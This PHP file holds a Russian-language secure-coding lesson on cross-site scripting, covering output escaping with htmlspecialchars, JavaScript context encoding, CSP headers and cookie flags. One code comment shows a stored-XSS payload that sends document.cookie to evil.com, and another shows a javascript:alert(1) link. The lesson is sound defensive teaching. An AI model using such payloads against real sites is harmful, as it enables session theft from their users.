<?php return ['title' => 'XSS атаки и защита', 'content' => <<<'HTML'
<h1>XSS — Cross-Site Scripting</h1>
<p>XSS — внедрение вредоносного JavaScript-кода на страницу. Самая распространённая уязвимость в вебе.</p>

<h2>Как работает атака</h2>
<pre><code class="language-php">// Пользователь сохранил в профиле имя:
// &lt;script&gt;document.location='http://evil.com?c='+document.cookie&lt;/script&gt;

// Небезопасный вывод:
echo $user['name']; // выполнит скрипт!

// Безопасный вывод:
echo htmlspecialchars($user['name']); // покажет как текст</code></pre>

<h2>htmlspecialchars() — главный инструмент</h2>
<pre><code class="language-php">// Всегда при выводе данных от пользователя в HTML
echo htmlspecialchars($data, ENT_QUOTES, 'UTF-8');

// Создай хелпер чтобы не писать каждый раз:
function e(mixed $value): string {
    return htmlspecialchars((string)$value, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');
}

echo e($user['name']);
echo e($article['title']);</code></pre>

<h2>Три контекста — три способа защиты</h2>
<pre><code class="language-php">// 1. Внутри HTML тегов — htmlspecialchars
&lt;h1&gt;&lt;?= e($title) ?&gt;&lt;/h1&gt;

// 2. Внутри HTML атрибутов — тоже htmlspecialchars
&lt;input value="&lt;?= e($value) ?&gt;"&gt;

// 3. Внутри JavaScript — json_encode
&lt;script&gt;
    var userName = &lt;?= json_encode($user['name']) ?&gt;;
&lt;/script&gt;</code></pre>

<div class="info-box danger">
    <div class="info-box-title">🔴 Никогда не делай так</div>
    <pre><code class="language-php">// XSS через атрибут события
echo '&lt;a href="' . $url . '"&gt;'; // если $url = javascript:alert(1)

// XSS через innerHTML
echo '&lt;script&gt;document.body.innerHTML="' . $text . '"&lt;/script&gt;';</code></pre>
</div>

<h2>Content Security Policy (CSP)</h2>
<p>HTTP-заголовок который запрещает браузеру выполнять сторонние скрипты:</p>
<pre><code class="language-php">// Запрещает выполнение inline скриптов и загрузку скриптов с других доменов
header("Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'self' https://cdn.jsdelivr.net");
header("X-XSS-Protection: 1; mode=block");
header("X-Content-Type-Options: nosniff");</code></pre>

<h2>Хранимый XSS vs Отражённый XSS</h2>
<ul>
    <li><strong>Хранимый (Stored)</strong> — скрипт сохраняется в БД и выполняется при каждом просмотре. Самый опасный.</li>
    <li><strong>Отражённый (Reflected)</strong> — скрипт передаётся в URL: <code>?q=&lt;script&gt;...&lt;/script&gt;</code> и сразу выводится.</li>
</ul>

<div class="info-box tip">
    <div class="info-box-title">✅ Чеклист защиты от XSS</div>
    <ul>
        <li>Всегда <code>htmlspecialchars()</code> при выводе данных от пользователя</li>
        <li>Используй <code>json_encode()</code> при выводе данных в JavaScript</li>
        <li>Добавь CSP заголовки</li>
        <li>Флаг <code>httpOnly</code> у cookie — JS не сможет их прочитать</li>
        <li>Флаг <code>secure</code> у cookie — только HTTPS</li>
    </ul>
</div>
HTML];
